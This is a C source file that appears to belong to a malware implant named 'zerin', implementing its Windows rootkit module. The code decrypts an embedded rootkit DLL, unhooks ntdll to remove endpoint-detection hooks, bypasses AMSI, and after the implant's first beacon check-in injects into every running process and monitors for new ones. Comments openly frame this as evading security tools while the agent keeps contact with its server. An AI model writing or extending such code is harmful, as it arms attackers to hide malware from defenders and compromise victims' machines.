#include "zerin.h"
#include <stdio.h>

#ifdef _WIN32

#include "rootkit.h"

volatile LONG g_rootkit_active = 0;
volatile LONG g_rootkit_injected_count = 0;

// Forward declarations (defined in inject.c)
int rk_decrypt_dll(void);
void rk_wipe_dll(void);

int rootkit_init(zerin_config_t *cfg) {
    if (!cfg->rootkit_enabled) return 0;

#ifdef _DEBUG
    printf("[ROOTKIT] Initializing rootkit subsystems...\n");
#endif

    // Phase 0: Decrypt the embedded rootkit DLL
    int decrypt_result = rk_decrypt_dll();
#ifdef _DEBUG
    printf("[ROOTKIT] DLL decrypt: %s (code %d)\n",
           decrypt_result == 0 ? "OK" : "FAILED", decrypt_result);
#endif

    if (decrypt_result != 0) {
#ifdef _DEBUG
        printf("[ROOTKIT] Aborting — DLL decrypt failed\n");
#endif
        return decrypt_result;
    }

    // Phase 1: Unhook ntdll to remove EDR hooks
    int unhook_result = rootkit_unhook_ntdll();
#ifdef _DEBUG
    printf("[ROOTKIT] ntdll unhook: %s (code %d)\n",
           unhook_result == 0 ? "OK" : "FAILED", unhook_result);
#endif

    // Phase 2: Bypass AMSI in our own process
    int amsi_result = rootkit_bypass_amsi();
#ifdef _DEBUG
    printf("[ROOTKIT] AMSI bypass: %s (code %d)\n",
           amsi_result == 0 ? "OK" : "skipped/failed", amsi_result);
#endif

    // NOTE: Injection is deferred until after the first successful beacon.
    // This ensures the agent can connect before spending time injecting
    // into other processes. Call rootkit_start_injection() after checkin.

    InterlockedExchange(&g_rootkit_active, 1);
#ifdef _DEBUG
    printf("[ROOTKIT] Rootkit active (injection deferred until after checkin)\n");
#endif
    return 0;
}

// Background thread: inject into all running processes, then start the
// process monitor. Runs asynchronously so the beacon loop isn't blocked.
static DWORD WINAPI injection_thread_proc(LPVOID param) {
    (void)param;

    // Brief delay to let the beacon loop start first — the agent should
    // be actively beaconing before we spend time injecting.
    Sleep(2000);

    int count = rootkit_inject_all();
#ifdef _DEBUG
    printf("[ROOTKIT] Injected into %d processes\n", count);
#endif

    // Start shared memory listener (primary — instant NtResumeThread notifications)
    rootkit_start_shm_listener();

    // Start polling monitor (fallback — catches processes from unhooked parents)
    rootkit_start_monitor();

    return (DWORD)count;
}

int rootkit_start_injection(void) {
    if (!InterlockedCompareExchange(&g_rootkit_active, 1, 1)) return -1;

#ifdef _DEBUG
    printf("[ROOTKIT] Starting process injection (background)...\n");
#endif

    // Launch injection in a background thread so the beacon loop
    // can start immediately. Without this, inject_all() blocks the
    // main thread for 10-30+ seconds and the server marks us dead.
    HANDLE hThread = CreateThread(NULL, 0, injection_thread_proc, NULL, 0, NULL);
    if (hThread) {
        CloseHandle(hThread);  // Detach — let it run independently
    }

    return 0;
}

void rootkit_cleanup(void) {
    if (!InterlockedCompareExchange(&g_rootkit_active, 1, 1)) return;
    rootkit_stop_shm_listener();
    rootkit_stop_monitor();
    rk_wipe_dll();
    InterlockedExchange(&g_rootkit_active, 0);
}

// Phase 3 injection engine, process monitor, and status reporting
// are implemented in inject.c

#endif // _WIN32
